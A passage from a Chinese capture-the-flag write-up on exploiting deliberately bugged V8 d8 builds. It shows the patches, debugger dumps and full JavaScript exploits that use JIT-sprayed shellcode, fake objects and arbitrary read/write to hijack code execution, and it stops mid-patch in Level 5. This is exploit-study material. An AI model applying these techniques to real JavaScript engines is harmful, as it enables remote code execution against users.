```

添加了`GetAddressOf` , `ArbRead32` , `ArbWrite32` 三个函数

这是三个v8中重要的原语 , 获取obj地址/任意地址读写

#### GetAddressOf

```
+void Shell::GetAddressOf(const v8::FunctionCallbackInfo<v8::Value>& info) {
+  v8::Isolate* isolate = info.GetIsolate();
+
+  if (info.Length() == 0) {
+    isolate->ThrowError("First argument must be provided");
+    return;
+  }
+
+  internal::Handle<internal::Object> arg = Utils::OpenHandle(*info[0]);
+  if (!IsHeapObject(*arg)) {
+    isolate->ThrowError("First argument must be a HeapObject");
+    return;
+  }
+  internal::Tagged<internal::HeapObject> obj = internal::Cast<internal::HeapObject>(*arg);
+
+  uint32_t address = static_cast<uint32_t>(obj->address());
+  info.GetReturnValue().Set(v8::Integer::NewFromUnsigned(isolate, address));
+}
```

先是检查参数是否是堆上obj

然后获取obj的地址并使用u32进行截断得到obj的压缩指针返回给

也就是获得obj的压缩指针

#### ArbRead32

```
+void Shell::ArbRead32(const v8::FunctionCallbackInfo<v8::Value>& info) {
+	Isolate *isolate = info.GetIsolate();
+	if (info.Length() != 1) {
+		isolate->ThrowError("Need exactly one argument");
+		return;
+	}
+	internal::Handle<internal::Object> arg = Utils::OpenHandle(*info[0]);
+	if (!IsNumber(*arg)) {
+		isolate->ThrowError("Argument should be a number");
+		return;
+	}
+	internal::PtrComprCageBase cage_base = internal::GetPtrComprCageBase();
+	internal::Address base_addr = internal::V8HeapCompressionScheme::GetPtrComprCageBaseAddress(cage_base);
+	uint32_t addr = static_cast<uint32_t>(internal::Object::NumberValue(*arg));
+	uint64_t full_addr = base_addr + (uint64_t)addr;
+	uint32_t result = *(uint32_t *)full_addr;
+	info.GetReturnValue().Set(v8::Integer::NewFromUnsigned(isolate, result));
+}
```

检查参数是否是一个数字, 然后获取`cage_base`(也就是GetAddressOf截断的那部分数值)并加在参数上

最后将结果转化为u32指针并解引用 , 把内容返还给用户

也就是任意地址读, 参数为一个压缩指针

#### ArbWrite32

```
+void Shell::ArbWrite32(const v8::FunctionCallbackInfo<v8::Value>& info) {
+	Isolate *isolate = info.GetIsolate();
+	if (info.Length() != 2) {
+		isolate->ThrowError("Need exactly 2 arguments");
+		return;
+	}
+	internal::Handle<internal::Object> arg1 = Utils::OpenHandle(*info[0]);
+	internal::Handle<internal::Object> arg2 = Utils::OpenHandle(*info[1]);
+	if (!IsNumber(*arg1) || !IsNumber(*arg2)) {
+		isolate->ThrowError("Arguments should be numbers");
+		return;
+	}
+	internal::PtrComprCageBase cage_base = internal::GetPtrComprCageBase();
+	internal::Address base_addr = internal::V8HeapCompressionScheme::GetPtrComprCageBaseAddress(cage_base);
+	uint32_t addr = static_cast<uint32_t>(internal::Object::NumberValue(*arg1));
+	uint32_t value = static_cast<uint32_t>(internal::Object::NumberValue(*arg2));
+	uint64_t full_addr = base_addr + (uint64_t)addr;
+	*(uint32_t *)full_addr = value;
+}
```

需要两个参数, 都是数字

将一参加上`cage_base`后解引用 , 然后将二参赋值给刚刚的结果

也就是向任意压缩指针内写入任意u32数值

#### jit喷洒

从这里开始我们就没有现成的rwx区域了

我们需要欺骗d8让它将我们自己写的函数转化为rwx区域内的机器码

然后使用jop将简短的shellcode连接最终rce

jit喷洒 : <https://www.matteomalvica.com/blog/2024/06/05/intro-v8-exploitation-maglev/#jit-spraying-shellcode>

![image-20251208215906071](./images/01.webp)

可以看到我们的第一个gadget位于rwx+0x6b的位置

```
pwndbg> job 0x366b002c00a5
0x366b002c00a5: [Code]
 - map: 0x366b00000d61 <Map[64](CODE_TYPE)>
 - kind: MAGLEV
 - deoptimization_data_or_interpreter_data: 0x366b002c0011 <Other heap object (PROTECTED_FIXED_ARRAY_TYPE)>
 - position_table: 0x366b00180011 <Other heap object (TRUSTED_BYTE_ARRAY_TYPE)>
 - instruction_stream: 0x5555b79c0031 <InstructionStream MAGLEV>
 - instruction_start: 0x5555b79c0040
 - is_turbofanned: 0
 - stack_slots: 5
 - marked_for_deoptimization: 0
 - embedded_objects_cleared: 0
 - can_have_weak_objects: 1
 - instruction_size: 392
 - metadata_size: 40
 - inlined_bytecode_size: 0
 - osr_offset: -1
 - handler_table_offset: 40
 - unwinding_info_offset: 40
 - code_comments_offset: 40
 - instruction_stream.relocation_info: 0x366b002c0089 <Other heap object (TRUSTED_BYTE_ARRAY_TYPE)>
 - instruction_stream.body_size: 432

--- Disassembly: ---
kind = MAGLEV
stack_slots = 5
compiler = maglev
address = 0x366b002c00a5

Instructions (size = 392)
0x5555b79c0040     0  8b59f4               movl rbx,[rcx-0xc]
0x5555b79c0043     3  4903de               REX.W addq rbx,r14
0x5555b79c0046     6  f6431e20             testb [rbx+0x1e],0x20
0x5555b79c004a     a  0f85b09d00a0         jnz 0x5555579c9e00  (CompileLazyDeoptimizedCode)    ;; near builtin entry
0x5555b79c0050    10  49b9c1421d006b360000 REX.W movq r9,0x366b001d42c1    ;; object: 0x366b001d42c1 <FeedbackVector[1]>
0x5555b79c005a    1a  41f6410d2e           testb [r9+0xd],0x2e
0x5555b79c005f    1f  0f855b9800a0         jnz 0x5555579c98c0  (MaglevOptimizeCodeOrTailCallOptimizedCodeSlot)    ;; near builtin entry
0x5555b79c0065    25  55                   push rbp
0x5555b79c0066    26  4889e5               REX.W movq rbp,rsp
0x5555b79c0069    29  56                   push rsi
0x5555b79c006a    2a  57                   push rdi
0x5555b79c006b    2b  50                   push rax
0x5555b79c006c    2c  493b65a0             REX.W cmpq rsp,[r13-0x60] (external value (StackGuard::address_of_jslimit()))
0x5555b79c0070    30  730a                 jnc 0x5555b79c007c  <+0x3c>
0x5555b79c0072    32  b8b0010000           movl rax,0x1b0
0x5555b79c0077    37  e8c49700a0           call 0x5555579c9840  (MaglevFunctionEntryStackCheck_WithoutNewTarget)    ;; near builtin entry
0x5555b79c007c    3c  498b7d48             REX.W movq rdi,[r13+0x48] (external value (Heap::NewSpaceAllocationTopAddress()))
0x5555b79c0080    40  4c8d5750             REX.W leaq r10,[rdi+0x50]
0x5555b79c0084    44  4d3b5550             REX.W cmpq r10,[r13+0x50] (external value (Heap::NewSpaceAllocationLimitAddress()))
0x5555b79c0088    48  0f83fe000000         jnc 0x5555b79c018c  <+0x14c>
0x5555b79c008e    4e  4d895548             REX.W movq [r13+0x48] (external value (Heap::NewSpaceAllocationTopAddress())),r10
0x5555b79c0092    52  4883c701             REX.W addq rdi,0x1
0x5555b79c0096    56  488bc7               REX.W movq rax,rdi
0x5555b79c0099    59  b9a9080000           movl rcx,0x8a9    ;; (compressed) object: 0x366b000008a9 <Map(FIXED_DOUBLE_ARRAY_TYPE)>
0x5555b79c009e    5e  894fff               movl [rdi-0x1],rcx
0x5555b79c00a1    61  b90e000000           movl rcx,0xe
0x5555b79c00a6    66  894f03               movl [rdi+0x3],rcx
0x5555b79c00a9    69  49ba4831d24831f6eb0c REX.W movq r10,0xcebf63148d23148
0x5555b79c00b3    73  c4c1f96ec2           vmovq xmm0,r10
0x5555b79c00b8    78  c5fb114707           vmovsd [rdi+0x7],xmm0
0x5555b79c00bd    7d  49bab86c61670090eb0c REX.W movq r10,0xceb900067616cb8
0x5555b79c00c7    87  c4c1f96ec2           vmovq xmm0,r10
0x5555b79c00cc    8c  c5fb11470f           vmovsd [rdi+0xf],xmm0
0x5555b79c00d1    91  49ba48c1e0209090eb0c REX.W movq r10,0xceb909020e0c148
0x5555b79c00db    9b  c4c1f96ec2           vmovq xmm0,r10
0x5555b79c00e0    a0  c5fb114717           vmovsd [rdi+0x17],xmm0
0x5555b79c00e5    a5  49babb6361746690eb0c REX.W movq r10,0xceb9066746163bb
0x5555b79c00ef    af  c4c1f96ec2           vmovq xmm0,r10
0x5555b79c00f4    b4  c5fb11471f           vmovsd [rdi+0x1f],xmm0
0x5555b79c00f9    b9  49ba4809d8509090eb0c REX.W movq r10,0xceb909050d80948
0x5555b79c0103    c3  c4c1f96ec2           vmovq xmm0,r10
0x5555b79c0108    c8  c5fb114727           vmovsd [rdi+0x27],xmm0
0x5555b79c010d    cd  49ba4889e7909090eb0c REX.W movq r10,0xceb909090e78948
0x5555b79c0117    d7  c4c1f96ec2           vmovq xmm0,r10
0x5555b79c011c    dc  c5fb11472f           vmovsd [rdi+0x2f],xmm0
0x5555b79c0121    e1  49ba6a3b580f05cccccc REX.W movq r10,0xcccccc050f583b6a
0x5555b79c012b    eb  c4c1f96ec2           vmovq xmm0,r10
0x5555b79c0130    f0  c5fb114737           vmovsd [rdi+0x37],xmm0
0x5555b79c0135    f5  488d5040             REX.W leaq rdx,[rax+0x40]
0x5555b79c0139    f9  488bc7               REX.W movq rax,rdi
0x5555b79c013c    fc  488bfa               REX.W movq rdi,rdx
0x5555b79c013f    ff  bb21b81c00           movl rbx,0x1cb821    ;; (compressed) object: 0x366b001cb821 <Map[16](PACKED_DOUBLE_ELEMENTS)>
0x5555b79c0144   104  895fff               movl [rdi-0x1],rbx
0x5555b79c0147   107  498d9e25070000       REX.W leaq rbx,[r14+0x725]
0x5555b79c014e   10e  895a03               movl [rdx+0x3],rbx
0x5555b79c0151   111  894207               movl [rdx+0x7],rax
0x5555b79c0154   114  894a0b               movl [rdx+0xb],rcx
0x5555b79c0157   117  488b45f0             REX.W movq rax,[rbp-0x10]
0x5555b79c015b   11b  8b4017               movl rax,[rax+0x17]
0x5555b79c015e   11e  4903c6               REX.W addq rax,r14
0x5555b79c0161   121  83680704             subl [rax+0x7],0x4
0x5555b79c0165   125  0f8c34000000         jl 0x5555b79c019f  <+0x15f>
0x5555b79c016b   12b  488bc2               REX.W movq rax,rdx
0x5555b79c016e   12e  4c8b45e8             REX.W movq r8,[rbp-0x18]
0x5555b79c0172   132  488be5               REX.W movq rsp,rbp
0x5555b79c0175   135  5d                   pop rbp
0x5555b79c0176   136  4983f801             REX.W cmpq r8,0x1
0x5555b79c017a   13a  0f8f03000000         jg 0x5555b79c0183  <+0x143>
0x5555b79c0180   140  c20800               ret 0x8
0x5555b79c0183   143  4159                 pop r9
0x5555b79c0185   145  4a8d24c4             REX.W leaq rsp,[rsp+r8*8]
0x5555b79c0189   149  4151                 push r9
0x5555b79c018b   14b  c3                   retl
0x5555b79c018c   14c  ba50000000           movl rdx,0x50
0x5555b79c0191   151  e8eaa400a0           call 0x5555579ca680  (AllocateInYoungGeneration)    ;; near builtin entry
0x5555b79c0196   156  488bf8               REX.W movq rdi,rax
0x5555b79c0199   159  e9f8feffff           jmp 0x5555b79c0096  <+0x56>
0x5555b79c019e   15e  cc                   int3l
0x5555b79c019f   15f  52                   push rdx
0x5555b79c01a0   160  57                   push rdi
0x5555b79c01a1   161  48be05021c006b360000 REX.W movq rsi,0x366b001c0205    ;; object: 0x366b001c0205 <NativeContext[295]>
0x5555b79c01ab   16b  ff75f0               push [rbp-0x10]
0x5555b79c01ae   16e  b801000000           movl rax,0x1
0x5555b79c01b3   173  498d9d404febfe       REX.W leaq rbx,[r13-0x114b0c0]
0x5555b79c01ba   17a  e8015a0aa0           call 0x555557a65bc0  (CEntry_Return1_ArgvOnStack_NoBuiltinExit)    ;; near builtin entry
0x5555b79c01bf   17f  5f                   pop rdi
0x5555b79c01c0   180  5a                   pop rdx
0x5555b79c01c1   181  eba8                 jmp 0x5555b79c016b  <+0x12b>
0x5555b79c01c3   183  cc                   int3l
0x5555b79c01c4   184  41ff55d8             call [r13-0x28]

Inlined functions (count = 0)

Deoptimization Input Data (deopt points = 1)
 index  bytecode-offset    pc
     0               -1   184

Safepoints (entries = 3, byte size = 37, tagged slots = 0, untagged slots = 0)
0x5555b79c007c     3c  num extra spill slots: 0  deopt      0 trampoline:    184
0x5555b79c0196    156  num extra spill slots: 0
0x5555b79c01bf    17f  num extra spill slots: 2  registers: 11

RelocInfo (size = 20)
0x5555b79c004c  near builtin entry
0x5555b79c0052  full embedded object  (0x366b001d42c1 <FeedbackVector[1]>)
0x5555b79c0061  near builtin entry
0x5555b79c0078  near builtin entry
0x5555b79c009a  compressed embedded object  (0x366b000008a9 <Map(FIXED_DOUBLE_ARRAY_TYPE)> compressed)
0x5555b79c0140  compressed embedded object  (0x366b001cb821 <Map[16](PACKED_DOUBLE_ELEMENTS)> compressed)
0x5555b79c0192  near builtin entry
0x5555b79c01a3  full embedded object  (0x366b001c0205 <NativeContext[295]>)
0x5555b79c01bb  near builtin entry
```

我们要用到的结构是

```
shellcode ---+
             ↓
           code ---+
                   ↓
           instruction_start(rwx)
```

### EXP

```js
const shellcode = () => {return [
    1.9710255944286777e-246,
    1.971136949489835e-246,
    1.97118242283721e-246,
    1.9711826272864685e-246,
    1.9712937950614383e-246,
    -1.6956275879669133e-231];}
for(let i=0;i<0x10000;i++){shellcode();}
addr=GetAddressOf(shellcode);
//%DebugPrint(shellcode);
//%SystemBreak();
console.log(addr.toString(16))
code=ArbRead32(addr+0xc);
rwx =ArbRead32(code-1+0x14);
console.log("rwx : "+rwx);
sc = rwx + 0x69 + 2;
ArbWrite32(code - 1 + 0x14,sc);
//%SystemBreak();
shellcode();
```

## Level 3

### 分析

完整的patch如下

```
diff --git a/src/d8/d8.cc b/src/d8/d8.cc
index facf0d86d79..0299ed26802 100644
--- a/src/d8/d8.cc
+++ b/src/d8/d8.cc
@@ -1283,6 +1283,52 @@ struct ModuleResolutionData {

 }  // namespace

+void Shell::GetAddressOf(const v8::FunctionCallbackInfo<v8::Value>& info) {
+  v8::Isolate* isolate = info.GetIsolate();
+
+  if (info.Length() == 0) {
+    isolate->ThrowError("First argument must be provided");
+    return;
+  }
+
+  internal::Handle<internal::Object> arg = Utils::OpenHandle(*info[0]);
+  if (!IsHeapObject(*arg)) {
+    isolate->ThrowError("First argument must be a HeapObject");
+    return;
+  }
+  internal::Tagged<internal::HeapObject> obj = internal::Cast<internal::HeapObject>(*arg);
+
+  uint32_t address = static_cast<uint32_t>(obj->address());
+  info.GetReturnValue().Set(v8::Integer::NewFromUnsigned(isolate, address));
+}
+
+void Shell::GetFakeObject(const v8::FunctionCallbackInfo<v8::Value>& info) {
+	v8::Isolate *isolate = info.GetIsolate();
+	Local<v8::Context> context = isolate->GetCurrentContext();
+
+	if (info.Length() != 1) {
+		isolate->ThrowError("Need exactly one argument");
+		return;
+	}
+
+	Local<v8::Uint32> arg;
+	if (!info[0]->ToUint32(context).ToLocal(&arg)) {
+		isolate->ThrowError("Argument must be a number");
+		return;
+	}
+
+	uint32_t addr = arg->Value();
+
+	internal::PtrComprCageBase cage_base = internal::GetPtrComprCageBase();
+	internal::Address base_addr = internal::V8HeapCompressionScheme::GetPtrComprCageBaseAddress(cage_base);
+	uint64_t full_addr = base_addr + (uint64_t)addr;
+
+	internal::Tagged<internal::HeapObject> obj = internal::HeapObject::FromAddress(full_addr);
+	internal::Isolate *i_isolate = reinterpret_cast<internal::Isolate*>(isolate);
+	internal::Handle<internal::Object> obj_handle(obj, i_isolate);
+	info.GetReturnValue().Set(ToApiHandle<v8::Value>(obj_handle));
+}
+
 void Shell::ModuleResolutionSuccessCallback(
     const FunctionCallbackInfo<Value>& info) {
   DCHECK(i::ValidateCallbackInfo(info));
@@ -3364,7 +3410,11 @@ Local<FunctionTemplate> Shell::CreateNodeTemplates(

 Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   Local<ObjectTemplate> global_template = ObjectTemplate::New(isolate);
-  global_template->Set(Symbol::GetToStringTag(isolate),
+  global_template->Set(isolate, "GetAddressOf",
+                       FunctionTemplate::New(isolate, GetAddressOf));
+  global_template->Set(isolate, "GetFakeObject",
+                       FunctionTemplate::New(isolate, GetFakeObject));
+/*  global_template->Set(Symbol::GetToStringTag(isolate),
                        String::NewFromUtf8Literal(isolate, "global"));
   global_template->Set(isolate, "version",
                        FunctionTemplate::New(isolate, Version));
@@ -3385,13 +3435,13 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   global_template->Set(isolate, "readline",
                        FunctionTemplate::New(isolate, ReadLine));
   global_template->Set(isolate, "load",
-                       FunctionTemplate::New(isolate, ExecuteFile));
+                       FunctionTemplate::New(isolate, ExecuteFile));*/
   global_template->Set(isolate, "setTimeout",
                        FunctionTemplate::New(isolate, SetTimeout));
   // Some Emscripten-generated code tries to call 'quit', which in turn would
   // call C's exit(). This would lead to memory leaks, because there is no way
   // we can terminate cleanly then, so we need a way to hide 'quit'.
-  if (!options.omit_quit) {
+/*  if (!options.omit_quit) {
     global_template->Set(isolate, "quit", FunctionTemplate::New(isolate, Quit));
   }
   global_template->Set(isolate, "testRunner",
@@ -3410,7 +3460,7 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   if (i::v8_flags.expose_async_hooks) {
     global_template->Set(isolate, "async_hooks",
                          Shell::CreateAsyncHookTemplate(isolate));
-  }
+  }*/

   return global_template;
 }
diff --git a/src/d8/d8.h b/src/d8/d8.h
index a19d4a0eae4..fbb091afbaf 100644
--- a/src/d8/d8.h
+++ b/src/d8/d8.h
@@ -507,6 +507,8 @@ class Shell : public i::AllStatic {
   };
   enum class CodeType { kFileName, kString, kFunction, kInvalid, kNone };

+  static void GetAddressOf(const v8::FunctionCallbackInfo<v8::Value>& args);
+  static void GetFakeObject(const v8::FunctionCallbackInfo<v8::Value>& args);
   static bool ExecuteString(Isolate* isolate, Local<String> source,
                             Local<String> name,
                             ReportExceptions report_exceptions,
```

增加了两个函数`GetAddressOf`与`GetFakeObject`,其中`GetAddressOf`的实现同 `level2`

```
+void Shell::GetFakeObject(const v8::FunctionCallbackInfo<v8::Value>& info) {
+	v8::Isolate *isolate = info.GetIsolate();
+	Local<v8::Context> context = isolate->GetCurrentContext();
+
+	if (info.Length() != 1) {
+		isolate->ThrowError("Need exactly one argument");
+		return;
+	}
+
+	Local<v8::Uint32> arg;
+	if (!info[0]->ToUint32(context).ToLocal(&arg)) {
+		isolate->ThrowError("Argument must be a number");
+		return;
+	}
+
+	uint32_t addr = arg->Value();
+
+	internal::PtrComprCageBase cage_base = internal::GetPtrComprCageBase();
+	internal::Address base_addr = internal::V8HeapCompressionScheme::GetPtrComprCageBaseAddress(cage_base);
+	uint64_t full_addr = base_addr + (uint64_t)addr;
+
+	internal::Tagged<internal::HeapObject> obj = internal::HeapObject::FromAddress(full_addr);
+	internal::Isolate *i_isolate = reinterpret_cast<internal::Isolate*>(isolate);
+	internal::Handle<internal::Object> obj_handle(obj, i_isolate);
+	info.GetReturnValue().Set(ToApiHandle<v8::Value>(obj_handle));
+}
```

参数为一个数字

将这个数字加上`cage_base`后无条件当作`double_arrray_obj`返回

#### obj结构

回顾一下

```
pwndbg> x/wx 0x367c00042c64
0x367c00042c64:	0x001cafa5(map)
pwndbg>
0x367c00042c68:	0x00000725(properties)
pwndbg>
0x367c00042c6c:	0x001d3695(elements)
pwndbg>
0x367c00042c70:	0x00000008(lenth)
```

map用来标记obj的形状 : 是什么类型的obj, 有什么内联/外联属性…

properties是存放外联属性, 比如obj.first , obj.second…

elements是元素指针, 指向存放obj[0],obj[1]…的真实地址

lenth是obj元素的个数

#### fakeobj

我们要伪造一个obj , 最低限度是需要伪造这四个成员

map很好得到, 我们可以随便读取一个double_array.map的压缩指针就可以直接拿来用

properties在这里没有必要用, 直接填0x725就可以了

**element**是重点 , 如果我们可以控制element为address-8(减去了element的头部数据: element的map和lenth成员) , 就可以使用obj[0]这样的形式向address写入任意内容(这里的address也是压缩指针, 但是写入的内容是八字节)

lenth随便填一个数就可以了, 一边任意地址写也不需要很长

#### 堆风水

这四个成员可以写在一个double_array中 , 使用 GetAddressOf(array)+offset获得element(也就是fake_obj的地址)

风水可以这样堆

![image-20251208221751151](./images/02.webp)

然后就可以写出`aar/aaw`原语, 后续的做法就和 `Level 2` 一样了

### EXP

```
//prepare
var f64 = new Float64Array(1);
var u64 = new BigUint64Array(f64.buffer);
var u32 = new Uint32Array(f64.buffer);
function i2f(i){u64[0]=BigInt(i);return f64[0];}
function f2i(i){f64[0]=i;return u64[0];}
function u2f(low,hig){u32[0]=low;u32[1]=hig;return f64[0];}
function f2l(i){f64[0]=i;return u32[0];}
function i2l(i){u64[0]=i;return u32[0];}
const shellcode = () => {return [
    1.9710255944286777e-246,
    1.971136949489835e-246,
    1.97118242283721e-246,
    1.9711826272864685e-246,
    1.9712937950614383e-246,
    -1.6956275879669133e-231];}
for(let i=0;i<0x10000;i++){shellcode();}
//make AAR & AAW
var a = [1.1, 1.1, 1.1];//    1
var fake_map = [i2f(0x31040404001c0261n), i2f(0x0a0007ff11000844n)];//
var fele = GetAddressOf(a)+0x18;
var map_addr=GetAddressOf(fake_map)+0x54;
var farry = [u2f(map_addr+1,0),u2f(fele+1,100)];//   3
fake_obj=GetFakeObject(GetAddressOf(farry)+0x54);// fake
function aar(addr){farry[1]=u2f(addr-8+1,100);return f2i(fake_obj[0]);}
function aaw(addr,val){farry[1]=u2f(addr-8+1,100);fake_obj[0]=i2f(val);}
var code = i2l(aar(GetAddressOf(shellcode)+0xc));
//console.log(code.toString(16));
rwx = aar(code-1+0x14);
console.log("0x"+rwx.toString(16));
var sc = rwx + 0x69n + 2n;
aaw(code-1+0x14,sc);
shellcode();
```

这里fake_map直接从一个double_array上复制了, 因为压缩指针的关系这个偏移还是很稳定的

## Level 4

### 分析

```
diff --git a/BUILD.gn b/BUILD.gn
index c0192593c4a..83e264723f7 100644
--- a/BUILD.gn
+++ b/BUILD.gn
@@ -1889,6 +1889,7 @@ if (v8_postmortem_support) {
 }

 torque_files = [
+  "src/builtins/array-setlength.tq",
   "src/builtins/aggregate-error.tq",
   "src/builtins/array-at.tq",
   "src/builtins/array-concat.tq",
diff --git a/src/builtins/array-setlength.tq b/src/builtins/array-setlength.tq
new file mode 100644
index 00000000000..4a2a864af44
--- /dev/null
+++ b/src/builtins/array-setlength.tq
@@ -0,0 +1,14 @@
+namespace array {
+transitioning javascript builtin
+ArrayPrototypeSetLength(
+  js-implicit context: NativeContext, receiver: JSAny)(length: JSAny): JSAny {
+    try {
+      const len: Smi = Cast<Smi>(length) otherwise ErrorLabel;
+      const array: JSArray = Cast<JSArray>(receiver) otherwise ErrorLabel;
+      array.length = len;
+    } label ErrorLabel {
+        Print("Nope");
+    }
+    return receiver;
+}
+}
diff --git a/src/d8/d8.cc b/src/d8/d8.cc
index facf0d86d79..382c015bc48 100644
--- a/src/d8/d8.cc
+++ b/src/d8/d8.cc
@@ -3364,7 +3364,7 @@ Local<FunctionTemplate> Shell::CreateNodeTemplates(

 Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   Local<ObjectTemplate> global_template = ObjectTemplate::New(isolate);
-  global_template->Set(Symbol::GetToStringTag(isolate),
+/*  global_template->Set(Symbol::GetToStringTag(isolate),
                        String::NewFromUtf8Literal(isolate, "global"));
   global_template->Set(isolate, "version",
                        FunctionTemplate::New(isolate, Version));
@@ -3385,13 +3385,13 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   global_template->Set(isolate, "readline",
                        FunctionTemplate::New(isolate, ReadLine));
   global_template->Set(isolate, "load",
-                       FunctionTemplate::New(isolate, ExecuteFile));
+                       FunctionTemplate::New(isolate, ExecuteFile));*/
   global_template->Set(isolate, "setTimeout",
                        FunctionTemplate::New(isolate, SetTimeout));
   // Some Emscripten-generated code tries to call 'quit', which in turn would
   // call C's exit(). This would lead to memory leaks, because there is no way
   // we can terminate cleanly then, so we need a way to hide 'quit'.
-  if (!options.omit_quit) {
+/*  if (!options.omit_quit) {
     global_template->Set(isolate, "quit", FunctionTemplate::New(isolate, Quit));
   }
   global_template->Set(isolate, "testRunner",
@@ -3410,7 +3410,7 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   if (i::v8_flags.expose_async_hooks) {
     global_template->Set(isolate, "async_hooks",
                          Shell::CreateAsyncHookTemplate(isolate));
-  }
+  }*/

   return global_template;
 }
diff --git a/src/init/bootstrapper.cc b/src/init/bootstrapper.cc
index 48249695b7b..f3379ac47ec 100644
--- a/src/init/bootstrapper.cc
+++ b/src/init/bootstrapper.cc
@@ -2531,6 +2531,8 @@ void Genesis::InitializeGlobal(Handle<JSGlobalObject> global_object,
     JSObject::AddProperty(isolate_, proto, factory->constructor_string(),
                           array_function, DONT_ENUM);

+    SimpleInstallFunction(isolate_, proto, "setLength",
+                          Builtin::kArrayPrototypeSetLength, 1, true);
     SimpleInstallFunction(isolate_, proto, "at", Builtin::kArrayPrototypeAt, 1,
                           true);
     SimpleInstallFunction(isolate_, proto, "concat",
```

只增加了一个函数`setLength`

```
+namespace array {
+transitioning javascript builtin
+ArrayPrototypeSetLength(
+  js-implicit context: NativeContext, receiver: JSAny)(length: JSAny): JSAny {
+    try {
+      const len: Smi = Cast<Smi>(length) otherwise ErrorLabel;
+      const array: JSArray = Cast<JSArray>(receiver) otherwise ErrorLabel;
+      array.length = len;
+    } label ErrorLabel {
+        Print("Nope");
+    }
+    return receiver;
+}
+}
```

将二参写入this指针指向的obj的lenth成员

也就是无限长度的堆溢出

#### obj成员

我们能无限长度堆溢出 , 也就是可以篡改相邻obj的所有成员

```
pwndbg> x/wx 0x367c00042c64
0x367c00042c64:	0x001cafa5(map)
pwndbg>
0x367c00042c68:	0x00000725(properties)
pwndbg>
0x367c00042c6c:	0x001d3695(elements)
pwndbg>
0x367c00042c70:	0x00000008(lenth)
```

直接篡改element就可以达成如`Level 3`一样的aar/aaw

而`GetAddressOf`则可以靠堆溢出到一个obj_array的element的成员使用越界读直接获取

问题就被转化为`Level 2`了

#### 堆风水

![image-20251208222604736](./images/03.webp)

我们的理想情况是这些obj和它们的element成员都是相邻的

不过就算中间隔了几个幽灵obj也没关系, 反正堆溢出长度无限 ,gdb调试一下计算对偏移就好

### EXP

```
var f64 = new Float64Array(1);
var u64 = new BigUint64Array(f64.buffer);
var u32 = new Uint32Array(f64.buffer);
function i2f(i){u64[0]=BigInt(i);return f64[0];}
function f2i(i){f64[0]=i;return u64[0];}
function u2f(low,hig){u32[0]=low;u32[1]=hig;return f64[0];}
function u2i(low,hig){u32[0]=low;u32[1]=hig;return u64[0];}
function f2l(i){f64[0]=i;return u32[0];}
function i2l(i){u64[0]=i;return u32[0];}
function f2h(i){f64[0]=i;return u32[1];}
function i2h(i){u64[0]=i;return u32[1];}
//function bug(){%SystemBreak();}
//function peek(obj){%DebugPrint(obj);}
function log(msg){console.log(msg);}
//prepare
const shellcode = () => {return [
    1.9710255944286777e-246,
    1.971136949489835e-246,
    1.97118242283721e-246,
    1.9711826272864685e-246,
    1.9712937950614383e-246,
    -1.6956275879669133e-231];}
for(let i=0;i<0x10000;i++){shellcode();}
var a=new Array(0x20).fill(3.14159);
var b=new Array(0x20).fill(1.41482);
var obj=new Array(0x20).fill(a);
a.setLength(0x40000);
f_map=f2l(a[0x20]);
f_pro=f2h(a[0x20]);
b.setLength(0x40000);
obj_map=f2l(b[0x20]);
obj_pro=f2h(b[0x20]);

function GetAddressOf(Obj){obj[0]=Obj;b[0x20]=u2f(f_map,f_pro);return f2l(obj[0]);}
function aar(address){a[0x21]=u2f(address-8,0x200);return f2i(b[0]);}
function aaw(address,val){a[0x21]=u2f(address-8,0x200);b[0]=i2f(val);}
var sc = GetAddressOf(shellcode);
var code = i2l(aar(sc+0xc));
var rwx = aar(code+0x14);
aaw(code+0x14,rwx+0x69n+2n);
shellcode()
```

## Level 5

### 分析

完整patch内容如下

```
diff --git a/src/builtins/builtins-array.cc b/src/builtins/builtins-array.cc
index ea45a7ada6b..4ed66c8113f 100644
--- a/src/builtins/builtins-array.cc
+++ b/src/builtins/builtins-array.cc
@@ -407,6 +407,46 @@ BUILTIN(ArrayPush) {
   return *isolate->factory()->NewNumberFromUint((new_length));
 }

+BUILTIN(ArrayOffByOne) {
+	HandleScope scope(isolate);
+	Factory *factory = isolate->factory();
+	Handle<Object> receiver = args.receiver();
+
+	if (!IsJSArray(*receiver) || !HasOnlySimpleReceiverElements(isolate, Cast<JSArray>(*receiver))) {
+	  THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+    	factory->NewStringFromAsciiChecked("Nope")));
+	}
+
+	Handle<JSArray> array = Cast<JSArray>(receiver);
+
+	ElementsKind kind = array->GetElementsKind();
+
+	if (kind != PACKED_DOUBLE_ELEMENTS) {
+	  THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+    	factory->NewStringFromAsciiChecked("Need an array of double numbers")));
+	}
+
+	if (args.length() > 2) {
+	  THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+    	factory->NewStringFromAsciiChecked("Too many arguments")));
+	}
+
+	Handle<FixedDoubleArray> elements(Cast<FixedDoubleArray>(array->elements()), isolate);
+	uint32_t len = static_cast<uint32_t>(Object::NumberValue(array->length()));
+	if (args.length() == 1) {	// read mode
+		return *(isolate->factory()->NewNumber(elements->get_scalar(len)));
+	} else {	// write mode
+		Handle<Object> value = args.at(1);
+		if (!IsNumber(*value)) {
+		  THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+    		factory->NewStringFromAsciiChecked("Need a number argument")));
+		}
+		double num = static_cast<double>(Object::NumberValue(*value));
+		elements->set(len, num);
+		return ReadOnlyRoots(isolate).undefined_value();
+	}
+}
+
 namespace {

 V8_WARN_UNUSED_RESULT Tagged<Object> GenericArrayPop(Isolate* isolate,
diff --git a/src/builtins/builtins-definitions.h b/src/builtins/builtins-definitions.h
index 78cbf8874ed..8a0bd959a29 100644
--- a/src/builtins/builtins-definitions.h
+++ b/src/builtins/builtins-definitions.h
@@ -394,6 +394,7 @@ namespace internal {
